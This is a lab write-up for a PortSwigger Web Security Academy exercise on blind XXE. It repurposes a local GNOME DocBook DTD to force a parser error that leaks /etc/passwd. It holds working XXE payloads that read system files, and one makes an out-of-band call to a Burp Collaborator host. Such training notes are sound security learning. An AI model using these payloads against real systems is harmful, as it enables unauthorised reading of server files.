---
title: "XXE Reusing a Local DTD to Extract Data | PortSwigger"
description: >-
  XXE Reusing a Local DTD to Extract Data notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE Reusing a Local DTD to Extract Data

### Exploiting XXE to Retrieve Data by Repurposing a Local DTD

{% embed URL="https://portswigger.net/web-security/XXE/blind/lab-XXE-trigger-error-message-by-repurposing-local-dtd" %}

Operating a XXE vulnerability on  Check stock  functionality: the server scans XML but does not show the result directly. The approach is to refer to a local DTD present on the server and redefine an entity to cause an error containing `/etc/passwd` content.

Systems using the GNOME environment often have a local DTD located at `/usr/share/yelp/dtd/docbookx.dtd` that defines an entity named `ISOamso`. Using this already present DTD to inject malicious parametric entities

Force the XML parser to generate an error that discloses `/etc/passwd` content by redefining a local DTD entity.

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://w52exyblnbndiw6sm90k2j5ez55wtmhb.oastify.com"> %myFile;]>
<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{B4892CC1-937D-4F7D-B0FD-B84D8D889DC7}.png" alt=""><figcaption></figcaption></figure>

The previous attempt produces a server-side error.

<figure><img src="../../.gitbook/assets/{74B63CBB-7382-4266-A69F-5A4B5E1910B8}.png" alt=""><figcaption></figcaption></figure>

The local DTD is declared and the `ISOamso` entity is redefined to inject parametric entities that read `/etc/passwd` and then force an exfiltration by a non-existent entity to cause an error containing the read content.

{% code overflow="wrap" fullWidth="true" %}
```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:////usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; exfil SYSTEM &#x27;file:///noexist/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;exfil;
'>
%local_dtd;
]>
```
{% endcode %}

When the local DTD is included and the `ISOamso` entity is redefined as above, the parser attempts to resolve the `exfil` entity pointing to a non-existing path (`file:///noexist/...`). This resolution causes an error of the parser which, in its trace, includes the result of expansion — that is, the content of `/etc/passwd` appears in the error message returned by the server.

```xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:////usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; exfil SYSTEM &#x27;file:///noexist/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;exfil;
'>
%local_dtd;
]>
<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{FB3581D3-9B1D-4BE2-8EBD-C66EFE1791B4}.png" alt=""><figcaption></figcaption></figure>
